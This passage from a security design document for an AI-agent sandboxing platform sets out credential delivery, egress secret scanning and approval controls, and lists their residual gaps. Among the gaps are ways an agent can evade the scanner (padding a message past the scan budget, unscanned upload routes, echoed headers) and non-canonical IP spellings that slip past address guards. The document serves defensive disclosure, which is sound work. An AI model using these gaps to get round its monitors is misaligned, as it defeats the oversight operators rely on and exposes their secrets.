    - and regardless of whether a governance profile is assigned to them (`dropAdminOnlyEnvSecretGrants`).
- A component's `env` or `file` delivery is not a policy grant, and that switch does not govern it [0.8.9].
  - The component gate adds it after the policy is resolved, as an `owner_only` grant of the launching person's own secret, so no operator secret of the same name is read (`componentGrant` in [`internal/api/components_run.go`](../internal/api/components_run.go)).
  - The `custom_component` permission admits it on a person's own component, and the component's grant on an organisation's.
  - `components.deny_resident_delivery` refuses it for every component, an organisation's included, and header delivery keeps working (`ComponentSettings` in [`internal/types/site_config.go`](../internal/types/site_config.go)).
  - A variable name that decides how programs in the sandbox start or reach the network (`PATH`, `LD_*`, the proxy and trust variables, and others) is refused (`reservedComponentEnvNames` in [`internal/types/component.go`](../internal/types/component.go)).
- Prefer `api_key` (never resident) whenever the tool can be pointed at a host + header instead.

**`file_secret` — the same bounds, in a file [0.8.9].**

- Resolved at dispatch (`resolveFileSecretGrants` in [`internal/api/runs_dispatch_files.go`](../internal/api/runs_dispatch_files.go)), and put on the run's masking manifest before the sandbox is created.
  - The value is masked as stored and without its trailing line break (`fileSecretRenderings`).
  - `run.file_secret.resolve` names the file and the secret, never the value.
- The file sits under `/run/wardyn/secrets`, and its name is one name, never a path.
  - Docker writes it at mode `0400`, owned by the workload's user.
  - Kubernetes (0.10.0) has an init container running as the agent uid copy it from the Secret into a memory-backed volume at mode `0400`, owned by that uid, and the agent's containers never mount the Secret; a `file_secret` or component file is deleted after its first read (`agentSecretVolumes` in [`internal/runner/k8s/agent_secrets.go`](../internal/runner/k8s/agent_secrets.go)).
- A runner that cannot place a file fails the run before any value is read (`fileSecretRunnerDelivers` in [`internal/api/runs_dispatch_files.go`](../internal/api/runs_dispatch_files.go)).
- On Kubernetes a delivered file beside a shared drive is refused, because the drive must never take the pod's file-system group (`errAgentSecretBesideShare`).
- The broker refuses the kind for minting, as it refuses `env_secret`: killing the run stops the process and does not un-disclose the value.

**Everything else is never-resident** — `api_key`, a Bedrock **bearer** token and a
Claude sign-in's token, each the person's own on their model provider.

- The value is resolved at the injection sink or re-originated proxy-side, and the sandbox holds only a placeholder or an inert sentinel.
- A component's `header` delivery is an `api_key` grant and is never-resident too [0.8.9].
  - On a person's own component it carries their own secret, `owner_only`.
  - On an organisation's component a `shared` secret is the operator's, read from the operator's namespace and no other (`injectionGrantRead` in [`internal/api/runs_scm.go`](../internal/api/runs_scm.go)).
  - Every authored policy refuses the `shared` mark; only the component gate sets it.
- GitHub's `github_token` is never-resident as well, as the GitHub contrast above states.
  - On a brokered run the credential helper refuses every GitHub host and the proxy's mint route refuses the grant id, so the installation token never enters the sandbox.
  - A grant covering no repository mints nothing by any path (`MintInstallationToken` in [`internal/broker/github.go`](../internal/broker/github.go)).
- A Bedrock bearer provider is therefore the one to prefer when the never-resident posture matters.
  - A bearer token is a *static* `Authorization` header, so the proxy TLS-MITMs `bedrock-runtime.*` and injects it exactly like an api-key
    - (the CA private key stays in proxy memory; the host is an exact, non-wildcard MITM entry with a paired injection rule — the corp-artifact-host trust boundary in `isMITMHost`).
- That entry is authored as `host:port` — the data-plane port the run actually reaches (443 unless the provider's `bedrock.base_url` names another).
  - So the TLS termination and the bearer injection are scoped to that port exactly as an artifact redirect's are.
  - A CONNECT to the same host on any other port falls through as an opaque tunnel and is never offered the bearer.

**Never resident is not never readable: an allowed host can send the value back.**

- The proxy relays a destination's response to the sandbox as it arrives (`relay` in [`internal/egress/proxy/local_routes.go`](../internal/egress/proxy/local_routes.go)).
- So a host that echoes request headers returns the credential the proxy added, and the workload reads it in the response.
- Masking replaces the value in output Wardyn relays or stores. It does not remove it from the response the workload receives.
- `WARDYN_PROXY_RESPONSE_SCRUB` (0.10.0, on by default since 0.11.0) has the proxy replace a value it added with `<secret-hidden>` in the response's headers and body (`Proxy.scrubbed` in [`internal/egress/proxy/scrub.go`](../internal/egress/proxy/scrub.go)); exact bytes only, so a compressed or re-encoded echo still reaches the workload.
- Not holding the value also does not stop the workload from using it: a request it sends to that host carries the header.
- What bounds it:
  - the header goes only to the exact host its rule names, and a host carries one credential (`buildInjector` in [`internal/egress/proxy/inject.go`](../internal/egress/proxy/inject.go));
  - a member's inline `api_key` grant that names an operator's secret must match a pairing the operator listed, header and format included (`storedSecretPairingInCeiling` in [`internal/api/inline_policy_secrets.go`](../internal/api/inline_policy_secrets.go)).
- On a component's `shared` grant the echoed value is the operator's secret, returned into a member's sandbox (residual #64).
- [How a credential reaches a run](../docs/CREDENTIALS.md#residuals) states this residual for each kind.

**Known v1 coverage gaps (recorded honestly; not silent):**
- Only the **system prompt + the last message** of each turn are scanned.
  - Secrets in earlier seeded messages, in a 2nd+ new message appended the same turn, or split across turns are missed.
  - The primary inadvertent-leak paths (a fresh paste, a `tool_result` of a just-read file) are the last element and are covered — up to the per-request `scan_budget` below.
  - Once 4 MiB of spans have been scanned, the REST of that same message goes unscanned too.
  - So an agent that pads its newest message with 4 MiB of sub-`max_scan_bytes` blocks ahead of a secret is forwarded (fail-open by default; refused under `on_scanner_error=block`).
- A single span over `max_scan_bytes` (default **1 MiB**) or a body over **32 MiB**
  is forwarded **unscanned** (`span_oversize` / `body_oversize`). Fails **open** by
  default; `block` + `on_scanner_error=block` fails it **closed**.
- **Every POST on a brokered LLM route that is not `messages`/`count_tokens` (Anthropic) or `chat/completions` (OpenAI) is recorded `uninspected_channel`** and refused under fail-closed block — the classifiers' default arm, not an enumerated list (`classifyAnthropicLLM`/`classifyOpenAILLM`, [`internal/egress/proxy/llm_classify.go`](../internal/egress/proxy/llm_classify.go)).
  - That covers `POST /v1/messages/batches` (N prompts, different schema), the legacy `/v1/complete` and `/v1/completions`, OpenAI `/v1/responses` and `/v1/embeddings`, **and the vendors' content-upload surface** — Anthropic `POST /v1/files`, OpenAI `POST /v1/files` and the multipart `/v1/audio/{transcriptions,translations}` plus `/v1/audio/speech`.
  - Those upload paths used to fall to a quiet default: forwarded with the brokered credential, unscanned, with no scan block on the decision row and no fail-closed refusal.
    - So the strict operator's one hard control was bypassable by choosing a different suffix.
  - A bodiless read (`GET /v1/models`) is still quiet.
  - Base64 `image`/`document` bytes are scanned only under `scan_attachments` (opt-in, off by default).
  - `count_tokens` **is** scanned.
  - A block that cannot be base64-decoded under any known alphabet is recorded `attachment_decode_error` (not silently treated as a clean scan) and honors `on_scanner_error` exactly like `span_oversize`.
- A per-request **scan budget** (`scan_budget`, 4 MiB total scanned bytes across every span — on top of the per-span `max_scan_bytes` cap) bounds the CPU cost of an adversarial body split into many sub-`max_scan_bytes` spans
  - by actually stopping the scan once exhausted.
  - It fails **open** by default and honors `on_scanner_error=block` like every other skip reason above.
- A separate **findings cap** (`findings_capped`, 500 per request) bounds the NUMBER of findings one request reports —
  - not, by itself, the SIZE of the decision log, which is bounded separately by a 256-byte cap on each finding's `field_path`
    - (agent-authored JSON keys, `sanitizePath`, [`internal/contentscan/patterns.go`](../internal/contentscan/patterns.go); without it a 0.3 MiB body of enormous keys produced a 46 MB decision log under a cap that never fired).
  - It does **not** stop scanning either — the scan budget above is what bounds CPU.
  - Once the cap is exceeded, a finding AT OR ABOVE the policy's `block_min_severity` survives the truncation in EVERY mode:
    - under `mode=block` it is kept past the cap (up to a hard ceiling) and still blocks,
      - so an agent cannot buy a forward past its operator's block threshold by fanning out cheap low-severity noise ahead of the real secret;
    - under `mode=alert` — where the alert IS the product — it DISPLACES a retained finding below `block_min_severity`,
      - so the report stays exactly cap-sized and still names what the operator asked to hear about.
  - Findings below `block_min_severity` past the cap are dropped from the report, so a high-finding-count body's decision log is truncated, not complete.
  - The truncation is stated on the wire (`findings_capped`, `findings_past_cap`, `findings_total` on the scan summary) and recorded even when an earlier skip reason (`span_oversize`, `scan_budget`) already claimed `skip_reason`.
  - Only the reporting truncation itself fails **open** by default (honoring `on_scanner_error=block` like every other skip reason above) — enforcement of an already-detected qualifying finding never does.
- A rule's own **candidate and line-work bounds** (`rule_scan_incomplete`) bound the CPU one rule spends on one span of look-alikes:
  - the first 32 candidates of a rule are always judged, and the rest of the span is judged up to 4096 candidates and 8 MiB of line text, so a real token behind any number of look-alikes inside those bounds is found at its own position.
  - A span that outruns them is recorded `scan_incomplete`, with the rules named in `incomplete_rules`, never as a clean negative and never as a finding on an excused look-alike.
  - Under `mode=block`, an incomplete rule whose severity is at or above `block_min_severity` blocks whatever `on_scanner_error` says, so an agent cannot buy a forward by flooding a span with look-alikes ahead of the real secret; that holds for every incomplete rule, not only the 16 the audit row names.
  - An incomplete rule below `block_min_severity`, and any incomplete pass under `mode=alert`, fail **open** by default and honor `on_scanner_error=block` like every other skip reason above.
- **Walled-garden coverage (`inspect_forward_egress`, `classified_markers`):** inspection extends to the GENERIC plaintext-HTTP forward path (custom connectors) and to MCP/JSON-RPC bodies via the generic walker, and operator `classified_markers` flag proprietary-content egress.
  - But an **HTTPS** connector tunnels via opaque CONNECT and is **uninspected** unless MITM-eligible (`isMITMHost`, [`internal/egress/proxy/mitm.go`](../internal/egress/proxy/mitm.go)).
  - So most non-LLM HTTPS egress stays opaque (a `MITM-all-egress` mode is a deliberate future option, gated on cert-pinning / non-HTTP-over-443 risks).
  - DNS-tunnel and domain-fronting residuals (§5 #2, #3) are unchanged.
- **Upstream corp-proxy hop relaxes the resolved-IP PIN, not the guard.**
  - That mode is a supported, operator-configured egress lane (site-config only — not sandbox- or agent-controlled) and the intended path to internal/corporate endpoints from a sandbox with no direct internet route.
  - The *residual* is one relaxation: with `p.upstream` set the proxy hands the corp proxy the target HOSTNAME rather than a proxy-resolved-and-pinned IP, so the dial is not pinned to a proxy-resolved address; `egressTarget` still resolves the name for the guard and denies an answer in a blocked range (§4.2).
    - And only a name this proxy cannot resolve at all is forwarded unvetted (the `p.upstream` branch of `Proxy.egressTarget`, [`internal/egress/proxy/egress_target.go`](../internal/egress/proxy/egress_target.go)).
  - **Bounds, stated exactly so operators don't over- or under-read it:** this does NOT make private IPs reachable.
  - Reaching an internal-IP-resolving hostname still requires ALL of:
    - (1) an operator configured the upstream proxy,
    - (2) the run's own egress **policy** allows that hostname (default-deny allowlist + first-use approval + method rules, all unaffected),
    - and (3) the destination is named by HOSTNAME: a literal private/loopback/link-local/metadata IP is still denied at the literal-IP guard, **in every literal spelling** (see below).
  - Only the PIN is deferred, to the operator's own corp proxy; §4.2 states the two residuals that deferral leaves.
  - That literal-IP guard covers the NON-CANONICAL spellings too:
    - `net.ParseIP` accepts only the canonical dotted-quad, while `inet_aton(3)` — and so glibc `getaddrinfo`, and so the corp proxy that finally dials — also reads `127.1`, `0x7f000001` and `2130706433` as `127.0.0.1`, and `0251.0376.0.1` as
      `169.254.0.1`
    - (link-local — the octal example is NOT loopback; the pairing is pinned per host in `TestNonCanonicalLiteralIPIsDeniedLikeItsCanonicalSpelling`).
  - `net.ParseIP` is likewise nil for a ZONE-SUFFIXED IPv6 literal — `fe80::1%eth0`, and the RFC 6874 authority spelling `fe80::1%25eth0` — which `netip.ParseAddr` parses and `net.Dial` dials.
    - So the zone id alone used to decide the verdict for an address whose canonical spelling is denied.
  - `evaluate` step 0 and `egressTarget`'s upstream branch both re-run the block check on all of these (`nonCanonicalLiteralIP`, [`internal/egress/proxy/literal_ip_guard.go`](../internal/egress/proxy/literal_ip_guard.go)).
  - Deny only: such a spelling inherits no `allowed_domains` grant, and is refused wherever its address is denied: `denied_domains`, a live egress edit, a Kubernetes runner's hard deny.
  - Every other non-standard spelling is refused at step 0 on every run (`builtin:ip-spelling`): an all-numeric host or a zoned IPv6 address.
    - Programs differ on which address such a spelling names (`010.0.0.1` is `8.0.0.1` to `inet_aton` and `10.0.0.1` to a decimal parser), so no check of one decoded address binds the hop that dials it.
    - One in a policy entry, host rule, MCP server URL, live egress edit or any other host a run's config names is refused at write, and a stored one, or an upstream proxy URL held in a secret, stops the run at proxy load.
  - So is every host with a character outside ASCII (`builtin:non-ascii-host`).
    - One program maps `８.８.８.８` or a full-width `example.com` to the address or name a policy lists, and the next to another or to nothing.
    - A configured host with one is refused at write and at proxy load the same way, naming its `xn--` form where IDNA gives one.
  - A third EMBEDDED-v4 shape is covered on the canonical path rather than by that gap-filler:
    - the deprecated IPv4-compatible IPv6 form (`::127.0.0.1`, `::169.254.169.254`, RFC 4291 §2.5.5.1) is one `net.ParseIP` DOES parse,
    - and it carries a real IPv4 in its low 32 bits that `To4()` cannot see (`To4` unwraps only `::ffff:/96`), so every stdlib predicate answered false for it.
  - It is denied by `isBlockedIP`'s IPv4-compatible arm (`v4CompatibleEmbeddedV4`, [`internal/egress/proxy/policy.go`](../internal/egress/proxy/policy.go)), which re-runs the embedded address through the same check the NAT64 arm beside it uses.
    - So the form is bound at `evaluate` step 0 AND in `VetHost` (whose literal fast path calls that same predicate), not by one instead of the other.
  - Only the embedded address decides: `::8.8.8.8` stays reachable, so the arm can only add the denials the canonical spelling already gets.
  - **Residual, stated rather than hedged:** the guard refuses every ASCII spelling it cannot read as one standard address, and every non-ASCII host, but it knows only the embedded-v4 prefixes below.
  - A NETWORK-SPECIFIC RFC 6052 NAT64 prefix is unknowable here without operator config (`ipguard.NAT64Prefixes` carries the well-known `64:ff9b::/96` and local-use `64:ff9b:1::/48` only), so an address inside a site's own translation prefix is judged on its IPv6 form alone.
    - Under a corp upstream that is left to the operator's own egress controls, like any other name only that proxy resolves.
- The optional **sidecar** (`detector_sidecar_url`) treats an error/timeout/non-200 as a scanner error like the in-process detectors.
  - Fails **open** by default, and `on_scanner_error=block` **does** extend to it, so `block` with the sidecar as the *sole* detector refuses the request when it is down (recorded `sidecar_error`, distinct from a clean scan).
- **Deferred (documented, not built):** cross-request / split-across-turns secret
  tracking, field-level **redaction** (corrupts tool I/O + prompt caching), and
  response-side **SSE** scanning. Residuals, not silent gaps.
- The 32 MiB per-request buffer (only when inspection is enabled) raises proxy memory vs. the prior streaming path.
  - It is bounded per-request AND in aggregate.
    - The extractor's live-heap amplification (~5.3x, and independent of which detectors are on) means two concurrent in-cap bodies would exceed the proxy sidecar's 256 MiB cgroup cap.
    - So scans run side by side only while their bodies, plus 1 MiB each, fit within one largest body (`scanOverhead`, [`internal/egress/proxy/llm_budget.go`](../internal/egress/proxy/llm_budget.go)), and `wardyn-proxy` sets the Go GC's soft memory limit from that same cgroup ceiling at boot.
    - The buffered bytes are charged to a retained-bytes budget (`maxRetainedScanBytes`) from before the read until the request is done with them.
  - The scanning budget and the retained-bytes budget belong to one engine (`scanBudget`): the sidecar's single proxy, or one run's `via_org` engine inside wardynd. One run's inspections never wait on another run's.
  - A body is read before its share of the scanning budget is taken, so a body that arrives slowly holds only the bytes it has sent, never a share of that budget.
  - An over-budget request WAITS and is still fully inspected — load never turns into unscanned egress.
  - That wait is itself BOUNDED, by the request's own context and a wall-clock cap (`scanQueueWait` in [`internal/egress/proxy/llm_budget.go`](../internal/egress/proxy/llm_budget.go)), because nothing above the call bounds it:
    - the agent-facing listener sets `ReadTimeout 0` so that streaming bodies and CONNECT tunnels work,
    - and only the inner MITM server carries a whole-request deadline. A `via_org` engine's git broker route gets the same deadline (`ViaOrgEngine.ServeBroker`), since wardynd's listener sets none.
    - **Residual:** a body without a declared length is charged at the per-request ceiling until it ends, so slow bodies of that kind from one run's sandbox can fill that run's own budget and delay its other inspected requests until `scanQueueWait`.
  - A wait that expires, or a client that goes away, is DENIED with a 502 — the bound is not a way to get a body forwarded unscanned.
  - The cgroup limit alone was not a bound: without a soft limit the GC targets ~2x live heap and grows into the cap, and an OOM-killed sidecar takes the run's only network path with it.
- **TLS-MITM (`intercept_tls`) residuals:** the proxy sees DECRYPTED bodies for the intercepted hosts (added trust surface — the per-run CA private key in proxy memory).
  - The MITM core (terminate → leaf-mint → inspect → re-originate) is proven by an in-process test; the full container path is not proven in default CI.
  - **Interactive** runs install the per-run CA too: the container's main process is `agent-run --idle` (`idleCmd`, [`internal/runner/docker/driver_network.go`](../internal/runner/docker/driver_network.go)), which calls the same `install_mitm_ca` batch runs use ([`deploy/images/claude-code/agent-run`](../deploy/images/claude-code/agent-run), [`deploy/images/common/agent-run-lib.sh`](../deploy/images/common/agent-run-lib.sh)).
    - So a human driving `claude` in the attach shell trusts the proxy's TLS termination exactly as a batch run does.
  - SDK certificate pinning would break MITM (none today); the reverse-proxy API-key route remains the robust default.
- **JVM (keystore) and Deno (`DENO_CERT`) trust stores are not wired.**
  - `install_mitm_ca` writes the per-run CA for OpenSSL-shaped clients (`SSL_CERT_FILE`/`REQUESTS_CA_BUNDLE`/`CURL_CA_BUNDLE`) and Node (`NODE_EXTRA_CA_CERTS`) — never into a JVM's `cacerts` keystore or `DENO_CERT`.
  - A run whose task trusts a MITM'd host through a JVM HTTP client or Deno fails the TLS handshake to that host (closed-direction failure — a loud error, not a silent trust bypass or leaked credential) rather than succeeding through the intercept.
  - Fixing this needs a per-runtime trust-store import at the same install point, tracked as a follow-up.
  - **Scope:** MITM inspection is **not** mandatory for any egress class — only the LLM hosts (`api.anthropic.com`/`api.openai.com`) and the exact hosts dispatch writes into the run's `MITMHosts` are intercepted.
    - They include operator-configured corp artifact hosts, a model provider's host, the run's own AWS sign-in portal, and, since 0.8.9, the header host of a component attached to the run, on port `443` (`isMITMHost` in [`internal/egress/proxy/mitm.go`](../internal/egress/proxy/mitm.go)).
    - **Every other host, including internal endpoints reached via the upstream corp-proxy lane, is an opaque CONNECT tunnel Wardyn never TLS-terminates.**
  - So a JVM/Deno client reaching an internal API or corp SaaS is unaffected — the gap bites only when such a client is pointed at a MITM-eligible host.
  - Route it through a non-inspected lane, or wait on the follow-up.

### Four-eyes on egress approvals is bypassable by the admin token, by design

- `WARDYN_EGRESS_SECOND_HUMAN=1` (off by default) requires that the human who DECIDES an `egress_domain` approval is not the human who created the run — four-eyes on the one decision that widens what a running agent can reach.
- It is published here rather than in §4 because of the exemption it ships with.
- `WARDYN_CAPABILITY_SECOND_HUMAN=1` (off by default) is the same rule for the other decision a run's creator could make on their own: an Azure DevOps capability escalation, admin-class capabilities included.
- Without it, ownership of the run is the whole member rule for that kind.
- Everything below applies to it unchanged: the admin token bypasses it, the bypass is the same `approval.second_human.bypass` row (its `switch` field names which setting was bypassed), and local mode refuses it.

The residual is wider than the admin token.

- The switch governs escalation DECISIONS made during a run.
- An admin-tier creator can still list admin-class capabilities in `azure_devops_capabilities` when launching a run (`withPolicyCapabilities`); that standing list is out of the switch's scope and is bounded only by the Azure DevOps row's capability ceiling.
- A creator of a user type is bounded by the governance lists an administrator granted them, so for them the switch holds.

**A bare `WARDYN_ADMIN_TOKEN` caller BYPASSES the rule.**

- That caller is attributed `system`/`admin-token` (`actorFromRequest`, FIX #10) precisely because a shared token carries NO per-human identity.
- There is no second human to compare it against, and `X-Wardyn-Principal` is deliberately ignored off local mode so a token bearer cannot forge one.
- Refusing the token instead would lock an operator out of their own approval queue exactly when SSO is broken, so the bypass is the deliberate break-glass rather than an oversight.

The residual is therefore precise: **anyone holding the admin token can
single-handedly approve their own run's egress under a deployment that believes it
has four-eyes.**

- What bounds it is disclosure, not prevention — every bypass writes an `approval.second_human.bypass` audit event beside the `actor_type=system` `approval.decide`.
- So a SIEM rule can alert on one, and the gate is only as strong as the operator's handling of that token: SSO configured, token held out of band.
- Local mode carries the same shape under a different label.
- The injected operator IS a verified human, so a self-decision there is refused like any other, which is why this switch is not one to turn on for a single-dev machine.

### Constrained-admin mode is not separation of duties, and its break-glass is the admin token

- `WARDYN_GOVERN_ADMIN_RUNS` (off by default) governs an SSO admin's and an admin-role personal token's own runs like a member's: the governance profile, the capability grants, the quotas and the run doors all apply to them.
- It changes who stands outside governance when a run launches, and nothing else.
- Two residuals stay, and the mode does not claim otherwise.

**An admin still governs the governance.**

- Profiles, assignments, capability grants and role mappings are security-operator writes, and a super admin is a security operator.
- A constrained admin can widen their own profile and then launch inside it.
- Every such write is audited, but nothing stops it: the mode is not separation of duties on its own, and it needs a four-eyes rule on governance changes beside it.
- The same holds for the surfaces the mode leaves alone.
  - Site-config hosts, provider rows and a workspace's approved egress feed every run's egress, and a deployment's environment, which can turn the switch off, is the platform team's change control.

**The admin token and local mode stay break-glass.**

- Neither carries a person to resolve a profile for, so whoever holds the admin token runs ungoverned.
- With the switch on, each such launch carries `governance_exempt: true` on `run.create`, so a SIEM rule can alert on one.
  - That is disclosure, not prevention, exactly as for the four-eyes bypass above, and the gate is only as strong as the handling of the token (SSO configured, token held out of band).
- With no sign-in configured the switch binds nobody, and boot says so.
- With the switch off, the default, an SSO admin's own runs are ungoverned too and get the deployment default, not a member's profile. That is the documented posture, and the docs recommend the switch wherever admins sign in with SSO.
- `WARDYN_GOVERN_ADMIN_RUNS_EXEMPT` set to `recording` is the one deliberate exemption: Record Mode then runs for a governed admin with open egress and the operator's credential injections, and each recording is marked `governance_exempt` on `run.record.start`.

### Four-eyes on governance writes: what it guarantees, and nine residuals

- `WARDYN_GOVERNANCE_SECOND_HUMAN` (off by default) holds an authority-changing write as a pending change until a second, distinct human with the authority to make that write approves it.
- The covered set, the exemptions and the approver table are in [`docs/OPERATIONS.md`](../docs/OPERATIONS.md#four-eyes-on-governance-writes-a-walkthrough) "Four-eyes on governance writes: a walkthrough".
- A service identity carries any existing user type directly, so its create and any change of its sponsor
  are covered (governance change kind `service_identity`), held for a second security-tier human and
  applied only against the reviewed state.
- Turning inbound federation on and adding a trust are covered too (governance change kind `inbound_federation`), and need a signed-in person to propose and to approve. Turning it off and deleting a trust apply directly: they only stop tokens, and turning it off cancels a pending turn-on. With `WARDYN_GOVERNANCE_SECOND_HUMAN` unset, one admin does both alone (residual 100).
- It is published here because of what it leaves open.

**What it guarantees**, with SSO configured and the admin token held out of band:

- no single human changes the effect of a covered target through the governance, permissions, access,
  user-type or key-domain API;
- every change carries two named humans in the audit chain, a proposer and a distinct approver with
  the authority to make the write;
- every change applies against exactly the state the approver reviewed, or not at all.

**Residuals:**

1. **The admin token is the break-glass.** Its writes and approvals are single-human, and audited as
   `governance.change.bypass`. A deployment that wants the gate to bind holds the token out of band,
   as for the egress switch above.
2. **Local mode cannot enforce it.** Local mode authenticates nobody, so the proposer and the
   approver are both client-supplied. With the switch on every covered write and every approve or
   reject is refused `503`, and boot warns.
3. **The database is not four-eyed.** A database writer can change the target tables directly. That
   writes no audit row, so the audit chain cannot show it: only the database's own audit logging can.
   A target row with no `propose`/`approve` pair is a write that was not held, or the admin token's.
4. **Two authorised humans who collude defeat it,** as with any four-eyes control. Two principals with
   one mailbox are not two humans (the comparison is principal and email), but two people are.
5. **Each change is reviewed alone.** Two separately approved changes can compose into a widening
   neither diff shows, for example a grant plus an enforcement flip. The diff shows the target, not
   every person it reaches; the reach of a group assignment is the reviewer's judgment.
6. **A single-super-admin deployment cannot approve a role-mapping change** without a second super
   admin or the admin token.
7. **Pending changes notify nobody.** Notifications cover approval requests, not governance changes.
   An approver finds a change in the console's Changes tab or with `wardyn governance changes list`,
   and a change nobody looks at expires.
8. **Approver authority is the stamped role.** For an SSO session that is the role stamped at sign-in:
   a person demoted only at the identity provider keeps it until the session ends. An API token's role
   and revocation are re-read inside the approval transaction.
9. **Governance-adjacent writes stay single-human.**
   - `PUT /workspaces/{id}/approved-egress` and `/denied-egress`, and record-egress promotion;
   - `/policies`, `/site-config` and `/integrations`;
   - the approval `always` scope;
   - user-type create and delete (a new type reaches a person through a covered role-mapping write
     and a service identity through its covered create; a type that a mapping, or a service identity
     that is not retired, references cannot be deleted);
   - a service identity's description, suspend, unsuspend and retire;
   - `PUT /runners/settings`, which lets self-hosted runners register and connect at all; where a run may land (`deny_placements`) and what an org credential may reach there (`PUT /governance/credential-delivery`) stay covered;
   - `POST /admin/identities/{id}/unbind`, one super admin's act that clears the principal an Entra identity row is bound to, so the person's next sign-in binds it to a new pairwise `sub` after an app re-registration. It is refused for a deactivated or purged identity, and while the released principal holds an API token, an SSH key or a live run, sponsors a service identity or is named by a pending invitation. It cuts that `sub`'s sessions. The old principal's workspaces, stored credentials and drive stay under it, out of the person's reach;
   - the SCIM purge, which deletes the departed person's user-subject governance assignments and
     capability grants directly, without a pending change: the identity provider is the single
     authority for that write.

### Unit deciders: who may decide a hold, and five residuals

- A unit's [deciders](../docs/operations/deciders.md) name who besides the security tier decides each kind of hold for runs launched in it. Without rules nothing changes.
- `resolveDecider` in [`internal/api/deciders_resolve.go`](../internal/api/deciders_resolve.go) reads the rules, the grants and the caller's groups when a decision arrives, never when the hold is raised.
- `unit_admins` and `group:<name>` never match the run's creator, the sponsor of a service identity that created it, or its recorded author. A read that cannot tell counts as a match and refuses.
- A rule's `second_human` and `max_scope` bind security admins too, and while the rules cannot be read the narrowest of them binds. The admin token stays the audited break-glass for `second_human`.
- It is published here because of what it leaves open.

**Residuals:**

1. **While the rules are unreadable, only security decides, and only once.**
   - If the deciders table or the unit tree cannot be read, `deciderForDecide` in [`internal/api/deciders_resolve.go`](../internal/api/deciders_resolve.go) lets a security admin or the admin token decide as under the narrowest rule: `once` at most (`capScopeToRule`), and a second person (`requireSecondHumanUnder`).
   - It binds every hold a rule can name, whether or not a rule exists for it, until the rules can be read again. A host rule hold raised by a proxy of an earlier release, which takes no `once`, waits until then or until it times out.
   - The admin token stays the audited break-glass for the second person.
   - Everyone else is refused: the run's owner gets `503` `deciders_unreadable`, and any other member the usual `404`.
   - It is the availability trade: security must always be able to decide, and what it may grant is the least any rule allows.
2. **A revoke that lands during a decision does not undo it.** A decision reads the rule and the caller's grants, then commits through `decide` in [`internal/api/approvals.go`](../internal/api/approvals.go). A grant or group removed between the two does not stop that one decision. The egress grant check has the same window.
3. **Deciders see other people's holds.** A decider reads the host, the tool call, the push paths and who asked. They never see the run, its output or a terminal.
4. **A group decider is as current as its snapshot.** A person who leaves a group at the identity provider keeps deciding until their session ends or SCIM removes them. A token's group snapshot can be as old as the token. `WARDYN_ROLE_STAMP_TTL` (off by default) bounds both, and is advised when a group decides credentials or pushes.
5. **A downgrade widens.** A build without deciders ignores the `governance_unit_deciders` table, so a rule that left out `owner` stops binding and the run's owner decides again.

### Coalesced `auth.fail` rows: the peer address is not the bound

- Since 0.7.2 the control plane folds IDENTICAL `auth.fail` audit rows — same refusing boundary, same `reason`, same request path, whatever is refused between them — into the first row plus one **new** summary row carrying `count`/`peers`/`first_seen`/`last_seen` (`WARDYN_AUDIT_COALESCE_WINDOW`, default `5m`, `0` = off).
- The peer is NOT in the key.
  - Until 0.8 it was, and a caller that rotated its source address (or its ephemeral port, before that) opened a new streak and wrote a new row on every request, up to the rate limit.
- The summary carries the opening peer as `SourceIP`, `peers`, the number of distinct peer IPs folded (saturating at 100, so the set a streak holds is bounded), `peer_ips`, those addresses (capped at 100), and `peers_truncated`.
- It exists because a self-inflicted drip evicted everything else: one sidecar retrying a renew the control plane would never grant wrote one row a minute, forever, past a rate limiter set at 1/sec.
  - And it pushed every real security event out of the console's 1000-row window mid-investigation.

**`SourceIP` does not separate principals on a Kubernetes deployment either.**

- Wardyn reads `X-Forwarded-For` only from a `WARDYN_TRUSTED_PROXIES` peer (a header a client can set is not an identity), so behind an unlisted ingress or load balancer `SourceIP` is the proxy's address and every caller shares it.
- A credential-stuffing run against one path and reason therefore arrives as ONE streak on any deployment, and the fold is what a defender is reading.

What bounds that is the window, the count and the rate limiter, not the key:

- a streak closes after `WARDYN_AUDIT_COALESCE_WINDOW` of silence AND at 1000 rows, and at most 32 are open at once (a new key closes the quietest), so one summary row can never stand for unbounded volume;
- **the summary emit is charged to the same `auth.fail` rate limiter a first row pays**,
  - so the fold cannot be turned into an unmetered audit-write primitive by a client that changes the key every other request (a refused summary is dropped, and counted);
- and every folded row is still counted in `wardyn_auth_failed_suppressed_total` — the series OPERATIONS.md already tells an operator to alert on instead of the audit row count.

The residual, stated plainly: with the default window, a sustained same-reason burst from behind an
ingress is visible as a count on a periodic row rather than as one row per attempt. An operator who
wants row-per-attempt on the public lane sets the window to `0`, at the cost the limiter's own
residual already names.

### The setup gate trusts a daemon-marked flag, and is inert on a healthy install

- 0.7.8 moved the console's setup-funnel gate (`setupGateActive`) off a hard-coded id list and onto a `blocking` bool the daemon sets on individual `/setup/status` rows (`SetupCheck.Blocking`).
- Two consequences worth stating rather than leaving implicit.

**A `fail` row can now stop gating.**

- `k8s_egress_containment`'s `unenforced` arm — the cluster's CNI does not enforce `NetworkPolicy`, and the operator accepted that with `WARDYN_K8S_ALLOW_UNENFORCED_NETPOL=1` — is graded `fail` and was never marked `blocking`.
  - It is a fact about the SUBSTRATE's confinement (every sandbox this runner creates has unconfined egress), which the checklist, the banner and Audit all keep showing, but which the operator has already, explicitly, accepted.
- Confiscating the console over an accepted risk would not make the risk smaller; it would just make the accepting operator's own install harder to operate while they live with the choice they made.
- The bound is the same one that arm already carries elsewhere in this document.
  - The acceptance is loud (an env var an operator must set on purpose, an audited boot-time canary result) and visible everywhere the row renders, not hidden by this change.
- That arm's sibling, the `""` INDETERMINATE fail — a control plane reporting a Kubernetes runner but no canary verdict — carries no acceptance behind it, and is not marked `blocking` either.
- It stays covered in practice rather than by this flag.
  - A live daemon reaches that arm only when `Capabilities()` errors, which leaves the confinement-class list empty, and an empty list is exactly what makes `runner` fail — which IS blocking.
- The gate still fires; it fires on the row that means "this install cannot run anything", not on the row that means "this install cannot tell you about its network".

**On a healthy Helm install, none of the three blocking rows is ever set — the gate is
effectively inert there.**

- `runner` fails only with no live confinement class at all;
- `confinement_floor` warns only when the configured floor is a class the runner does not advertise;
- `sso_rbac` warns only with OIDC configured and neither a role mapping nor an operator allowlist (#484)
  - — though that last one is not merely a misconfiguration: a single-operator deployment is a perfectly fine install that this row still holds in the funnel until onboarding completes.
